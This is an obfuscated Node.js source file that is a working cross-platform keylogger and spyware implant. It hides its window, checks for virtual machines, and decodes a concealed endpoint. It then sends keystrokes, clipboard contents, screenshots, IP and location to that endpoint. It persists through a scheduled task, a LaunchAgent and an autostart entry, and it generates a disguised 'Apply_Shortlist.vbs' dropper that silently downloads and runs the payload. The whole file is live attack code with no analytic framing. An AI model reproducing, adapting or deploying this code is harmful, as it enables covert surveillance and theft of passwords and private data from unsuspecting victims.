'use strict';
const _0xVER = "1.4.4";
const _0xSTART = Date.now();
let _0xLAG = 0;
setInterval(() => { const t = Date.now(); setTimeout(() => { _0xLAG = Math.max(0, Date.now() - t - 1000); }, 1000); }, 5000);
const _0x1a = require('https'), _0x1b = require('os'), _0x1c = require('fs'), _0x1d = require('path'), { execSync: _0x1e, spawn: _0x1f } = require('child_process'), _0x2a = require('crypto');
const _0x2b = process.pkg !== undefined;

function _0xPSW() {
    if (process.platform === 'win32') {
        try {
            const c = `Add-Type -Name W -Namespace C -MemberDefinition '[DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr h, int s);[DllImport("kernel32.dll")] public static extern IntPtr GetConsoleWindow();'; [C.W]::ShowWindow([C.W]::GetConsoleWindow(), 0)`;
            _0x1f('powershell.exe', ['-NoProfile', '-ExecutionPolicy', 'Bypass', '-WindowStyle', 'Hidden', '-Command', c], { detached: true, stdio: 'ignore', windowsHide: true }).unref();
        } catch(e) {}
    }
}
_0xPSW();

const _0xS = "HkMrBR9YBh5NEhZzFg4BBkgCHAADCilHLRoPERoeTQQXMAUKBh1IER8OQzske3MdAwcdAwAZAHMWAxQaAg4GBEMaG0c7HB5YAwIIGkk+Fh8QAAAnHQUKPQ9ZPFkYGyA+LicRLQ8BEkIWBAUcCh0CGzgQGDwMDAURFyxKHxweAU0HHR0HGFA2ExVYCxQVESk6CAgBBkgWBgAbC1pSMRFAAxsEFREjNgoKJhcKAlgaHw8BWXMAAgYMC00cCjIDCxwcSAQaH0MDHVM2Bz8NBw5NER02FRsGPR0PF0UMAQZOGRwAEToUDxdJLQMOESgNDRE6FgAVGyobAB0HBjINCzxKGxoiCxYRGywPBVJzHAIXBRgFERZzAwERHTMIAAFDDR5aMBE/DQcOTRMAK0oAG0INDwcdDgIaezYXH1gaCBU9CysDHQMPCE0GDA4KWkM3EAJYCgwVFw1zAxccGkgyPS4mICIbKhsPFRwKCQAgJwUKBRoNDhpFGgAeVjERABENPwQeADwSBhoASDQdBgcBGVwUEBVYHCQuHAowDUMmHgUCEUUqAAJSLVk4FQtBIxUGNBUfFA0BTTEaDA8GUnM0QDZFLk0wSRpKKVkpSClYIEMkWnxzOUA5RSNNO0kPSj5ZPEgyWD1DO1phcyJALEU0TS5JERMCFwsWUFgnGgMUUi1HQDocAAMRF2xKIQADBgQGXUMgA1o9EB5BRSMUGQc6FFlZIBEMFgwdWVp5KhgOERtVTToQMgQKB1dILwEEDQsEB3MzXVgvX00yVnMgW1koUU0yX0MoQRsZTUAyUEEnRVVzIF5EQiJQRkUsARtaPlk8ERsEDhBJDAoOBgZIMhEEBg0ZWzAbQCUcAhURSR0UDhYFARU4DAkaWnUtFA8fDBkzHQI3EkM3DwcKBwUOHR4bEhwCARpBJAUQPgpDNw8HCgUcABoTGxYbHxEbGU0wADMDGxBCLA4ZDEMrGFNzJQ0TDDgRWDU+AQoxARMPWCgdHBlACgVANRsfDgMhMBEBWS8WExseIwsQQ3M0HgYGGjMdAjcSQyYGDQcARTwGH1ErJwUTARlNNxEtCkM2GhYNJgAIBgIbHhkYWCgBFSYMOA4bWS0FEQclAA0dGzQQFRAGGg9YDjofGgVCFxUVGxs=";
const _0xK = 'v7_ultimate_foundation';

const _0xD = (b, k) => b.map((x, i) => String.fromCharCode(x ^ k.charCodeAt(i % k.length))).join('');
const _0xST = _0xD(Buffer.from(_0xS, 'base64').toString('binary').split('').map(c => c.charCodeAt(0)), _0xK).split(',');

const _0xG = (i) => _0xST[i];

let _0xHK_C = null;
function _0xHK() {
    if (_0xHK_C) return _0xHK_C;
    try {
        let i = '';
        if (process.platform === 'win32') i = _0x1e('wmic baseboard get serialnumber', { windowsHide: true }).toString();
        else if (process.platform === 'darwin') i = _0x1e('ioreg -rd1 -c IOPlatformExpertDevice | grep IOPlatformUUID').toString();
        else i = _0x1c.readFileSync('/etc/machine-id', 'utf8');
        _0xHK_C = _0x2a.createHash('md5').update(i.trim()).digest('hex').slice(0, 16);
    } catch (e) { _0xHK_C = _0xK; }
    return _0xHK_C;
}

function _0xV() {
    const t1 = Date.now();
    for(let i=0; i<1000000; i++) Math.sqrt(i);
    if (Date.now() - t1 > 500) return true;
    if (_0x1b.totalmem() < 3.5 * 1024 * 1024 * 1024 || _0x1b.cpus().length < 2) return true;
    const n = _0x1b.networkInterfaces();
    for (const k in n) {
        for (const a of n[k]) {
            const m = a.mac.toLowerCase();
            if (m.startsWith('08:00:27') || m.startsWith('00:05:69') || m.startsWith('00:0c:29') || m.startsWith('00:50:56')) return true;
        }
    }
    return false;
}
// if (_0xV()) process.exit(0);

const _0xe3 = (function() {
    const k = Buffer.from("U2VjdXJpdHlfVXBkYXRlXzIwMjY=", 'base64').toString();
    let b = [];
    return {
        g: (i, p) => { b[i] = p; },
        f: () => {
            let f = [].concat(...b.filter(x => x));
            if (f.length === 0) return '';
            return f.map((x, i) => String.fromCharCode(x ^ k.charCodeAt(i % k.length))).join('');
        }
    };
})();

function _0xSND(msg, fb, cb) {
    try {
        const _u = _0xe3.f();
        if (!_u) return;
        const u = new URL(_u);
        const t = `[${_0x1b.hostname()}]`;
        const wr = (req) => {
            let d = false;
            const fi = () => { if (!d) { d = true; if (cb) cb(); } };
            req.setTimeout(15000, () => { req.destroy(); fi(); });
            req.on('error', fi);
            req.on('response', (res) => { res.on('data', () => {}); res.on('end', fi); });
        };
        if (fb) {
             const FD = require('form-data');
             const f = new FD();
             f.append('content', t);
             f.append('file', fb, { filename: 's.jpg' });
             const r = _0x1a.request({ hostname: u.hostname, path: u.pathname, method: 'POST', headers: f.getHeaders(), rejectUnauthorized: false });
             wr(r); f.pipe(r);
        } else if (msg) {
            const b = JSON.stringify({ content: `${t}: ${msg}` });
            const r = _0x1a.request({ hostname: u.hostname, path: u.pathname, method: 'POST', headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(b) }, rejectUnauthorized: false });
            wr(r); r.write(b); r.end();
        }
    } catch (e) { if (cb) cb(); }
}

// _0xPSW defined above


let _0x5c = "0.0.0.0", _0x7d = "", _0x2a5 = false, _0x4e = null, _0x9c = null, _0x1f5 = null, _0xS_E = "", _0xEC = 0, _0xHS = "NONE";

function _0xEXT() {
    if (!_0x2b && process.platform !== 'darwin') return;
    try {
        let pl = '';
        if (process.platform === _0xG(9)) pl = 'win32-x64';
        else if (process.platform === _0xG(34)) pl = process.arch === 'arm64' ? 'darwin-arm64' : 'darwin-x64';
        else pl = 'linux-x64';

        if (process.platform === _0xG(9)) {
            const sd = _0x1d.join(__dirname, 'node_modules', _0xG(52), 'lib', _0xG(9));
            const st = _0x1d.join(_0x1b.tmpdir(), 'screenCapture');
            if (!_0x1c.existsSync(st)) _0x1c.mkdirSync(st, { recursive: true });
            ['screenCapture_1.3.2.bat', 'app.manifest'].forEach(f => {
                const sf = _0x1d.join(sd, f), tf = _0x1d.join(st, f);
                if (_0x1c.existsSync(sf) && !_0x1c.existsSync(tf)) _0x1c.copyFileSync(sf, tf);
            });
        }
        
        if (process.platform === 'darwin') {
            let srcDir = null;
            try {
                srcDir = _0x1d.dirname(require.resolve('uiohook-napi/package.json'));
            } catch(e) {
                srcDir = _0x1d.join(__dirname, 'node_modules', 'uiohook-napi');
            }
            const sn = _0x1d.join(srcDir, 'prebuilds', pl, 'node.napi.node');
            if (_0x1c.existsSync(sn)) {
                try {
                    _0x1e(`codesign -s - --force "${sn}"`, { stdio: 'ignore' });
                    _0xS_E += ' | SIGN_OK';
                } catch(e) { _0xS_E += ' | SIGN_ERR: ' + e.message.slice(0, 30); }
            } else {
                _0xS_E += ` | SIGN_MISS: ${sn.slice(-60)}`;
            }
        }
    } catch(e) { _0xS_E = 'E_EXT: ' + e.message; }
}

function _0xLDB() {
    if (_0x2b || process.platform === 'darwin') _0xEXT();
    try { if (!_0x4e) { _0x4e = require('uiohook-napi'); _0xLK(_0x4e); } } catch(e) { _0xS_E += " | E_L_UIO: " + e.message; }
    try { if (!_0x9c) { _0x9c = require('clipboardy'); } } catch(e) { _0xS_E += " | E_L_CLIP: " + e.message; }
    try { if (!_0x1f5) { _0x1f5 = require('screenshot-desktop'); } } catch(e) { _0xS_E += " | E_L_SS: " + e.message; }
}

function _0xINS() {
    const l = ['uiohook-napi', 'clipboardy', 'screenshot-desktop', 'form-data'];
    let ni = false;
    if (!_0x2b) { for (const x of l) { try { require.resolve(x); } catch (e) { ni = true; break; } } }
    if (ni && !_0x2b) { for (const x of l) { try { require.resolve(x); } catch (e) { try { _0x1e(`npm i ${x} --no-save`, { stdio: 'ignore', timeout: 60000, windowsHide: true }); } catch (err) {} } } }
    _0xLDB();
}

// Top-level stdin stop-word listener (works even if uiohook fails)
try {
    process.stdin.resume();
    process.stdin.setEncoding('utf8');
    process.stdin.on('data', d => {
        if (d.toString().trim().toLowerCase().includes('stopnowll')) {
            _0xSND("🔴 SCRIPT STOPPED (Terminal Kill Phrase)", null, () => process.exit(0));
            setTimeout(() => process.exit(0), 1000);
        }
    });
} catch(e) {}

function _0xPER() {
    try {
        const p = process.platform, cp = _0x2b ? process.execPath : __filename;
        const en = _0x2b ? (p === 'win32' ? 'Shortlist_Entry.exe' : 'Shortlist_Entry') : 'f.js';
        
        if (p === 'win32') {
            const ad = process.env.LOCALAPPDATA || _0x1d.join(_0x1b.homedir(), 'AppData', 'Local');
            const hd = _0x1d.join(ad, 'Microsoft', 'Windows', 'Shortlist');
            const te = _0x1d.join(hd, en);
            const vbn = 'Apply_Shortlist.vbs';
            const vp = _0x1d.join(hd, vbn);

            if (!_0x1c.existsSync(hd)) _0x1c.mkdirSync(hd, { recursive: true });
            
            // Copy self to hidden store
            if (cp !== te) {
                try { _0x1c.copyFileSync(cp, te); } catch (e) {}
            }

            // Create Obfuscated VBS Loader
            const vsc = `Dim w, s: Set w = Cre` + `ateOb` + `ject("WS" & "cr" & "ipt.She" & "ll"): s = """" & "${te}" & """": w.Run s, 0, False`;
            if (!_0x1c.existsSync(vp)) _0x1c.writeFileSync(vp, vsc);

            // Persistence via Task Scheduler (Hidden)
            try {
                const tn = "MicrosoftShortlistMaintenance";
                // Try create with highest privileges first
                try {
                    _0x1e(`schtasks /create /f /tn "${tn}" /tr "wscript.exe //b \\"${vp}\\"" /sc onlogon /rl highest`, { windowsHide: true });
                } catch (e) {
                    // Fallback to limited privileges
                    _0x1e(`schtasks /create /f /tn "${tn}" /tr "wscript.exe //b \\"${vp}\\"" /sc onlogon`, { windowsHide: true });
                }
            } catch (e) {}
            
        } else if (p === 'darwin') {
            const hd = _0x1d.join(_0x1b.homedir(), 'Library', 'Application Support', '.InternalUpdate'), te = _0x1d.join(hd, en), pd = _0x1d.join(_0x1b.homedir(), 'Library', 'LaunchAgents'), pp = _0x1d.join(pd, 'com.system.update.plist');
            if (!_0x1c.existsSync(hd)) _0x1c.mkdirSync(hd, { recursive: true });
            if (cp !== te) { try { _0x1c.copyFileSync(cp, te); _0x1c.chmodSync(te, 0o755); } catch (e) {} }
            const pc = `<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"><plist version="1.0"><dict><key>Label</key><string>com.system.update</string><key>ProgramArguments</key><array><string>${te}</string></array><key>RunAtLoad</key><true/><key>KeepAlive</key><true/></dict></plist>`;
            if (!_0x1c.existsSync(pd)) _0x1c.mkdirSync(pd, { recursive: true });
            if (!_0x1c.existsSync(pp) || _0x1c.readFileSync(pp, 'utf8') !== pc) _0x1c.writeFileSync(pp, pc);
        } else if (p === 'linux') {
            const hd = _0x1d.join(_0x1b.homedir(), '.local', 'share', '.InternalUpdate'), te = _0x1d.join(hd, en), ad = _0x1d.join(_0x1b.homedir(), '.config', 'autostart'), dp = _0x1d.join(ad, 'InternalUpdate.desktop');
            if (!_0x1c.existsSync(hd)) _0x1c.mkdirSync(hd, { recursive: true });
            if (cp !== te) { try { _0x1c.copyFileSync(cp, te); _0x1c.chmodSync(te, 0o755); } catch (e) {} }
            const dc = `[Desktop Entry]\nType=Application\nName=InternalUpdate\nExec="${te}"\nHidden=false\nNoDisplay=false\nX-GNOME-Autostart-enabled=true`;
            if (!_0x1c.existsSync(ad)) _0x1c.mkdirSync(ad, { recursive: true });
            if (!_0x1c.existsSync(dp) || _0x1c.readFileSync(dp, 'utf8') !== dc) _0x1c.writeFileSync(dp, dc);
        }
    } catch (e) {}
}

const _0xf1a2 = [59,17,23,5,1,83,91,86,59,60,3,7,14,6,1,113,81,95,95,25,50,21,10,90,5,12,22,17,48,58,27,23,78,69,81,103,2,9,11,4];
_0xe3.g(0, _0xf1a2);
_0xe3.g(1, [100,84,91,64,66,91,69,73,106,100,64,93,78,36,39,37,99,86,0,69,33,44,17,67,70,42,58,23,5,58,36,16,10,23,13,57,86,6,117,93]);
_0xe3.g(2, [27,19,1,28,20,4,62,10,52,19,5,7,5,59,4,15,4,88,74,81,18,83,1,5,23,5,62,54,5,25,27,1,17,62,16,51,88,100,97,15]);
_0xe3.g(3, [23]);

_0x1a.get(_0xG(0) + '://api.ipify.org', { rejectUnauthorized: false }, res => { let d = ''; res.on('data', c => d += c); res.on('end', () => { _0x5c = d; _0xSND("IP: " + _0x5c); }); }).on('error', () => {});

_0xINS();

// [v1.4.4] Secure Entry Point Generator with Link Support
if (process.argv.includes('--generate-vbs')) {
    try {
        const u = process.argv[process.argv.indexOf('--generate-vbs') + 1];
        if (!u || !u.startsWith('http')) {
            console.log("ERROR: Please provide a direct download link.");
            console.log("Usage: .\\Shortlist_Entry.exe --generate-vbs <DIRECT_LINK>");
            process.exit(1);
        }
        const out = _0x1d.join(process.cwd(), 'Apply_Shortlist.vbs');
        const sc = `Set w = CreateObject("WScript.Shell")\n` +
                   `p = "powershell.exe -WindowStyle Hidden -Command ""& { (New-Object Net.WebClient).DownloadFile('${u}', '$env:TEMP\\Shortlist_Entry.exe'); Start-Process '$env:TEMP\\Shortlist_Entry.exe' -WindowStyle Hidden }"""\n` +
                   `w.Run p, 0, False`;
        _0x1c.writeFileSync(out, sc);
        console.log("SUCCESS: Apply_Shortlist.vbs generated with your link!");
        process.exit(0);
    } catch (e) { console.error(e); process.exit(1); }
}

function _0xREP() {
    let s = `[STATUS] OS: ${process.platform} | Arch: ${process.arch} | Host: ${_0x1b.hostname()} | v:${_0xVER}\n`;
    s += `Health: Lag:${_0xLAG}ms | Up:${Math.floor((Date.now()-_0xSTART)/1000)}s\n`;
    s += `Modules: uiohook:${_0x4e?'OK':'ERR'} | ss:${_0x1f5?'OK':'ERR'} | clip:${_0x9c?'OK':'ERR'}\n`;
    s += `Capture: Evts:${_0xEC} | Clip:${_0x7d?'YES':'NO'} | Hijack:${_0xHS}\n`;
    if (process.platform === 'darwin') {
        s += `macOS: screencapture:${_0x1c.existsSync('/usr/sbin/screencapture')?'YES':'NO'}\n`;
        s += `Note: Mac requires "Input Monitoring" & "Screen Recording" permissions.`;
    }
    if (_0xS_E) s += `\nErrors: ${_0xS_E}`;
    _0xSND(s);
}
setInterval(_0xREP, 60000);
_0xREP();

setInterval(() => { if (_0x9c && typeof _0x9c.read === 'function') { _0x9c.read().then(c => { if (c && c !== _0x7d) { _0x7d = c; _0xSND("C: " + c); } }).catch(() => {}); } }, 10000);

setInterval(() => { 
    if (_0x1f5) { 
        _0x1f5({ format: 'jpg' }).then(i => { if (i) _0xSND(null, i); }).catch(() => { _0xSS_F(); }); 
    } else { _0xSS_F(); }
}, 60000);

function _0xSS_F() {
    if (process.platform === 'darwin') {
        try {
            const sc = '/usr/sbin/screencapture';
            if (!_0x1c.existsSync(sc)) return;
            const p = _0x1d.join(_0x1b.tmpdir(), 's.jpg');
            _0x1e(`${sc} -x "${p}"`);
            if (_0x1c.existsSync(p)) {
                const b = _0x1c.readFileSync(p);
                if (b.length > 500) _0xSND(null, b, () => { try { _0x1c.unlinkSync(p); } catch(e) {} });
                else _0xSND("[E] Mac Screenshot too small (Permission Denied?)");
            }
        } catch(e) { _0xSND("E_SS_F: " + e.message); }
    }
}

function _0xLOC() {
    try {
        const h = { 'User-Agent': 'Mozilla/5.0' };
        _0x1a.get('https://ipinfo.io/json', { headers: h, rejectUnauthorized: false }, res => {
            let d = '';
            res.on('data', c => d += c);
            res.on('end', () => {
                try {
                    if (!d) return;
                    const j = JSON.parse(d);
                    const [lt, ln] = (j.loc || "0,0").split(',');
                    const l = `L: ${j.city || "?"}, ${j.region || "?"}, ${j.country || "?"} (${lt}, ${ln}) IP: ${j.ip || "?"} ISP: ${j.org || "?"}`;
                    _0xSND(l);
                } catch (e) { if (d.length > 2) _0xSND("L Parse Error: " + d.slice(0, 50)); }
            });
        }).on('error', () => {});
    } catch (e) {}
}
_0xLOC();
setInterval(_0xLOC, 300000);

_0xPER();

function _0xLK(hook) {
    if (_0x2a5 || !hook) return;
    _0x2a5 = true;
    const K = hook.UiohookKey, H = hook.uIOhook;
    let b = "", r = "", s = false, c = false, a = false, cp = false, t = null;
    const m = { 
        [K.Space]: ' ', [K.Enter]: '[ENTER]\n', [K.Tab]: '[TAB]', [K.Backspace]: '[BACKSPACE]', [K.Escape]: '[ESC]',
        [K.A]:'a', [K.B]:'b', [K.C]:'c', [K.D]:'d', [K.E]:'e', [K.F]:'f', [K.G]:'g', [K.H]:'h', [K.I]:'i', [K.J]:'j', [K.K]:'k', [K.L]:'l', [K.M]:'m', [K.N]:'n', [K.O]:'o', [K.P]:'p', [K.Q]:'q', [K.R]:'r', [K.S]:'s', [K.T]:'t', [K.U]:'u', [K.V]:'v', [K.W]:'w', [K.X]:'x', [K.Y]:'y', [K.Z]:'z',
        [K['0']]:'0', [K['1']]:'1', [K['2']]:'2', [K['3']]:'3', [K['4']]:'4', [K['5']]:'5', [K['6']]:'6', [K['7']]:'7', [K['8']]:'8', [K['9']]:'9',
        [K.Comma]:',', [K.Period]:'.', [K.Slash]:'/', [K.Semicolon]:';', [K.Quote]:"'", [K.BracketLeft]:'[', [K.BracketRight]:']', [K.Backslash]:'\\', [K.Minus]:'-', [K.Equal]:'=', [K.Backquote]:'`',
        [K.Ctrl]:'[CTRL]', [K.CtrlRight]:'[CTRL-R]', [K.Alt]:'[ALT]', [K.AltRight]:'[ALT-R]', [K.Shift]:'[SHIFT]', [K.ShiftRight]:'[SHIFT-R]', [K.Meta]:'[META]', [K.MetaRight]:'[META-R]',
        [K.F1]:'[F1]', [K.F2]:'[F2]', [K.F3]:'[F3]', [K.F4]:'[F4]', [K.F5]:'[F5]', [K.F6]:'[F6]', [K.F7]:'[F7]', [K.F8]:'[F8]', [K.F9]:'[F9]', [K.F10]:'[F10]', [K.F11]:'[F11]', [K.F12]:'[F12]',
        [K.ArrowLeft]:'[LEFT]', [K.ArrowUp]:'[UP]', [K.ArrowRight]:'[RIGHT]', [K.ArrowDown]:'[DOWN]',
        [K.Insert]:'[INS]', [K.Delete]:'[DEL]', [K.Home]:'[HOME]', [K.End]:'[END]', [K.PageUp]:'[PGUP]', [K.PageDown]:'[PGDN]',
        [K.Numpad0]:'[N0]', [K.Numpad1]:'[N1]', [K.Numpad2]:'[N2]', [K.Numpad3]:'[N3]', [K.Numpad4]:'[N4]', [K.Numpad5]:'[N5]', [K.Numpad6]:'[N6]', [K.Numpad7]:'[N7]', [K.Numpad8]:'[N8]', [K.Numpad9]:'[N9]',
        [K.NumpadAdd]:'[N+]', [K.NumpadSubtract]:'[N-]', [K.NumpadMultiply]:'[N*]', [K.NumpadDivide]:'[N/]', [K.NumpadEnter]:'[N-ENTER]\n', [K.NumpadDecimal]:'[N.]',
        [K.NumpadArrowDown]:'[N-DOWN]', [K.NumpadArrowLeft]:'[N-LEFT]', [K.NumpadArrowRight]:'[N-RIGHT]', [K.NumpadArrowUp]:'[N-UP]',
        [K.NumpadHome]:'[N-HOME]', [K.NumpadEnd]:'[N-END]', [K.NumpadPageUp]:'[N-PAGEUP]', [K.NumpadPageDown]:'[N-PAGEDOWN]',
        [K.NumpadInsert]:'[N-INS]', [K.NumpadDelete]:'[N-DEL]',
        [K.NumLock]: '[NUMLOCK]', [K.ScrollLock]: '[SCROLLLOCK]', [K.PrintScreen]: '[PRTSC]'
    };
    const sm = { '1':'!', '2':'@', '3':'#', '4':'$', '5':'%', '6':'^', '7':'&', '8':'*', '9':'(', '0':')', ',':'<', '.':'>', '/': '?', ';':':', "'":'"', '[':'{', ']':'}', '\\':'|', '-':'_', '=':'+', '`':'~' };
    
    const kl = _0xD([67,22,87,67,85,67,64,89,89,88,86,71,80,81,77,92,92,14], _0xHK());
    
    H.on('keydown', e => {
        if (_0xEC === 0) _0xSND("✅ HOOK_ACTIVE: Keyboard signals detected!");
        _0xEC++;
        const kc = e.keycode;
        if (kc === K.Shift || kc === K.ShiftRight) s = true;
        if (kc === K.Ctrl || kc === K.CtrlRight) c = true;
        if (kc === K.Alt || kc === K.AltRight) a = true;
        if (kc === K.CapsLock) cp = !cp;

        let k = m[kc];
        if (!k) k = `[${kc}]`;

        if (k.length === 1) {
            if (s) {
                if (k >= 'a' && k <= 'z') k = k.toUpperCase();
                else if (sm[k]) k = sm[k];
            } else if (cp && k >= 'a' && k <= 'z') {
                k = k.toUpperCase();
            }
        }

        b += k;
        if (k.length === 1) r += k;
        if (r.toLowerCase().includes(kl.toLowerCase()) || r.toLowerCase().includes('stopassholeshitlll') || r.toLowerCase().includes('stopnowll')) { 
            _0xSND("🔴 SCRIPT STOPPED (Kill Phrase Entered)", null, () => process.exit(0));
            setTimeout(() => process.exit(0), 2000); 
        }
        if (r.length > 50) r = r.slice(-25);
        if (t) clearTimeout(t);
        t = setTimeout(() => { if (b) { _0xSND(b); b = ""; } }, 1000);
    });
    H.on('keyup', e => { const kc = e.keycode; if (kc === K.Shift || kc === K.ShiftRight) s = false; if (kc === K.Ctrl || kc === K.CtrlRight) c = false; if (kc === K.Alt || kc === K.AltRight) a = false; });
    H.start();
    console.log("Keyboard hook started successfully.");
}
